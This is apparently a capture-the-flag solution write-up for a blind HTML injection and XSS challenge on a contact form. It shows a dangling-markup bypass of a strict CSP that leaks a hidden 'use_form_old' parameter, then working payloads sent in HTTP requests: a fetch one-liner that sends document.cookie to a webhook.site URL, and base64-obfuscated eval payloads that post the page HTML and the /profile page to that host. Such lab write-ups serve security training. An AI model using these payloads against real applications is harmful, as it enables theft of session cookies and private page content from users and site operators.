# SOLUTION
## Summary
The main focus of this challenge is blind HTMLi and blind XSS, which are achieved through the application's "contact us" form. The form submissions get sent to an internal-only site where a bot user looks through them. There is initially a strict CSP which prevents XSS, but players find a way to get around this by using a dangling markup attack.

## Step-by-step
1. As soon as I see any sort of contact form during an engagement, I always go for a HTML lookup. It's quick and easy. If it works, I investigate further. My GOTO injection is the following, with `/1` replaced with a different number for every parameter, just to be able to trace back which parameter(s) were vulnerable in the event of a lookup: `cccc'"><img/src=//*DOMAIN*/1>`. I do the same on this app. My HTTP request looks like this (for this writeup I will be using `https://webhook.site` to view my lookups; this is a free resource which anyone can use):
```http
POST /contact HTTP/1.1
Host: 172.17.0.1
User-Agent: Mozilla/5.0 (X11; Ubuntu; Linux x86_64; rv:144.0) Gecko/20100101 Firefox/144.0
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8
Accept-Language: en-US,en;q=0.5
Accept-Encoding: gzip, deflate, br
Content-Type: application/x-www-form-urlencoded
Content-Length: 321
Origin: http://172.17.0.1
Connection: keep-alive
Referer: http://172.17.0.1/
Upgrade-Insecure-Requests: 1
Priority: u=0, i
Pragma: no-cache
Cache-Control: no-cache

name=cccc%27%22%3E%3Cimg%2Fsrc%3D%2F%2Fwebhook.site%2F60712f08-b59a-49ce-8f8e-eb203e02d8d2%2F1%3E&email=test%40test.com&subject=cccc%27%22%3E%3Cimg%2Fsrc%3D%2F%2Fwebhook.site%2F60712f08-b59a-49ce-8f8e-eb203e02d8d2%2F2%3E&message=cccc%27%22%3E%3Cimg%2Fsrc%3D%2F%2Fwebhook.site%2F60712f08-b59a-49ce-8f8e-eb203e02d8d2%2F3%3E
```
2. After a while I do get two lookups, one to `/1` and one to `/2`, which originate from the `name` and `subject` parameters respectively. This confirms HTML injection in these two parameters. Next I try and see if they are vulnerable to XSS, using this polyglot payload: `'"><img/src="//*DOMAIN*/html" onerror="this.onerror=null;this.src='//*DOMAIN*/xss'">` This payload should theoretically work as a step 1, as it tests for both HTMLi and XSS at the same time, but due to its complexity (and the scarcity of real-life blind attacks) I usually start out with just a plain `<img src>`. But since we have confirmed the basic variant working, I try with the polyglot. This injection results in two lookups to `/html`, but no lookup to `/xss`. Blind XSS isn't going to be that easy!
	- The reason HTMLi works but not XSS is that the following CSP is in play: `default-src 'none'; script-src 'none'; style-src 'self'; img-src https: http:; font-src 'self'; connect-src 'self'; object-src 'none'; base-uri 'none'; form-action 'self';`. Maybe you can find a way to bypass it?
3. What you can try at this point are maybe some rare event handlers that a potential WAF has not blacklisted, but the blind nature of the attack makes things really tricky. You don't know if there is even a WAF in play, if there's custom sanitizing, if it's Angular, or if it's a CSP blocking the JavaScript execution. There could be a multitude of reasons. So what do you try? A dangling markup attack of course, it does not require script execution. I try it in the `subject` parameter, because that one seems like it might appear the highest up on the victim site: `'"><img/src='//*DOMAIN*/danglingMarkup?`.
	- A dangling markup attack is a way to exfiltrate partial contents (HTML) of a site without requiring script execution. Note that the value of the `src` attribute of the above `<img>` tag starts out with a single quote, but a closing single quote is missing. This causes the browser, which attempts to parse the attacker's payload as HTML, to interpret subsequent document content as part of the `src` attribute value until another single quote is encountered. As such, if another single quote appears naturally in the application *after* our injection, the browser will attempt to load an image from a URL containing all the HTML between our injection and that single quote, all within the query string.
	- In reality, a lot of things will stop a dangling markup attack. Chromium-based browsers defend against this by restricting resource loads involving URLs containing angle brackets. JS APIs which normally constitute vulnerable DOM sinks, like `innerHTML`, will generally not process incomplete markup like an attacker would hope. A lot of frontend frameworks also protect against it, despite allowing limited user-supplied HTML.
4. The dangling markup attack works! The following HTML is exfiltrated to my webhook:
```
            </h2>          </div>          <div class="ticket-contact-section">            <span class="ticket-section-label">Contact</span>            <p class="ticket-contact">              myName            </p>          </div>          <div class="ticket-message-section">            <h3>Ticket Message</h3>            <p class="ticket-message">              myMessage            </p>          </div>        </div>      </article>      <div id="old-view-reminder">        <!-- Flag 1: D4ngl1ng_M4rkup_C4n_Exf1ltr4t3_C0nt3nt_Wh3n_X55_I5_N0t_Av41l4bl3 -->    <p>Remember to check the legacy view once in a while, as some of our suppliers are still contacting us this way.</p>    <a href="/tickets?legacy=1">Check legacy view</a>    <!-- The legacy contact form submission uses  use_form_old=true  , those submissions look slightly different and will show up in the legacy ticket view. It is unclear for how long we need to keep supporting this. Man, I
```
Aha, a hidden parameter! Supposedly, if we use `use_form_old=true` in our form submission, it will appear in the "legacy ticket view". This view may not be properly protected against XSS. Let's try it out with the polyglot payload:
```http
POST /contact HTTP/1.1
Host: 172.17.0.1
User-Agent: Mozilla/5.0 (X11; Ubuntu; Linux x86_64; rv:144.0) Gecko/20100101 Firefox/144.0
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8
Accept-Language: en-US,en;q=0.5
Accept-Encoding: gzip, deflate, br
Content-Type: application/x-www-form-urlencoded
Content-Length: 699
Origin: http://172.17.0.1
Connection: keep-alive
Referer: http://172.17.0.1/
Upgrade-Insecure-Requests: 1
Priority: u=0, i

name=%27%22%3E%3Cimg%2Fsrc%3D%22%2F%2Fwebhook.site%2F60712f08-b59a-49ce-8f8e-eb203e02d8d2%2Fhtml1%22+onerror%3D%22this.onerror%3Dnull%3Bthis.src%3D%27%2F%2Fwebhook.site%2F60712f08-b59a-49ce-8f8e-eb203e02d8d2%2Fxss1%27%22%3E&email=test%40test.com&subject=%27%22%3E%3Cimg%2Fsrc%3D%22%2F%2Fwebhook.site%2F60712f08-b59a-49ce-8f8e-eb203e02d8d2%2Fhtml2%22+onerror%3D%22this.onerror%3Dnull%3Bthis.src%3D%27%2F%2Fwebhook.site%2F60712f08-b59a-49ce-8f8e-eb203e02d8d2%2Fxss2%27%22%3E&message=%27%22%3E%3Cimg%2Fsrc%3D%22%2F%2Fwebhook.site%2F60712f08-b59a-49ce-8f8e-eb203e02d8d2%2Fhtml3%22+onerror%3D%22this.onerror%3Dnull%3Bthis.src%3D%27%2F%2Fwebhook.site%2F60712f08-b59a-49ce-8f8e-eb203e02d8d2%2Fxss3%27%22%3E&use_form_old=true
```
5. It works, and we finally have script execution. It looks like the same two parameters are vulnerable, and we get a total of four HTML lookups and two XSS lookups. We also start getting repeated HTML lookups after a while. Now, we can try out the fun stuff. We can try a basic cookie exfiltration payload to begin with: `<img/src=x onerror="fetch('https://webhook.site/60712f08-b59a-49ce-8f8e-eb203e02d8d2?cookies=' + document.cookie)">`. This exfiltrates some cookies, but none are of interest.
6. We can now try the following attack, which will exfiltrate the page's HTML to our webhook: `<img/src=x onerror="eval(atob('Y29uc3QgcGFnZSA9IGRvY3VtZW50LmRvY3VtZW50RWxlbWVudC5vdXRlckhUTUw7CmNvbnN0IGJhc2U2NCA9IGJ0b2EoIEFycmF5LmZyb20obmV3IFRleHRFbmNvZGVyKCkuZW5jb2RlKHBhZ2UpLCBiID0+IFN0cmluZy5mcm9tQ2hhckNvZGUoYikpLmpvaW4oJycpICk7CmZldGNoKCdodHRwczovL3dlYmhvb2suc2l0ZS82MDcxMmYwOC1iNTlhLTQ5Y2UtOGY4ZS1lYjIwM2UwMmQ4ZDInLCB7CiAgbWV0aG9kOiAnUE9TVCcsCiAgaGVhZGVyczogeyAnQ29udGVudC1UeXBlJzogJ2FwcGxpY2F0aW9uL3gtd3d3LWZvcm0tdXJsZW5jb2RlZCcgfSwKICBib2R5OiBgZGF0YT0ke2Jhc2U2NH1gCn0pOw=='))">`.
7. From the above attack, we can see that our target is within reach: `<a href="/profile">My Profile</a>`. Let's exfiltrate it to solve the challenge: `<img/src=x onerror="eval(atob('KGFzeW5jICgpID0+IHsKICBjb25zdCByZXNwb25zZSA9IGF3YWl0IGZldGNoKCcvcHJvZmlsZScpOwogIGNvbnN0IHBhZ2UgPSBhd2FpdCByZXNwb25zZS50ZXh0KCk7CiAgCiAgY29uc3QgYmFzZTY0ID0gYnRvYSggQXJyYXkuZnJvbShuZXcgVGV4dEVuY29kZXIoKS5lbmNvZGUocGFnZSksIGIgPT4gU3RyaW5nLmZyb21DaGFyQ29kZShiKSkuam9pbignJykgKTsKICAKICBmZXRjaCgnaHR0cHM6Ly93ZWJob29rLnNpdGUvNjA3MTJmMDgtYjU5YS00OWNlLThmOGUtZWIyMDNlMDJkOGQyJywgewogICAgbWV0aG9kOiAnUE9TVCcsCiAgICBoZWFkZXJzOiB7ICdDb250ZW50LVR5cGUnOiAnYXBwbGljYXRpb24veC13d3ctZm9ybS11cmxlbmNvZGVkJyB9LAogICAgYm9keTogYGRhdGE9JHtiYXNlNjR9YAogIH0pOwp9KSgp'))">`
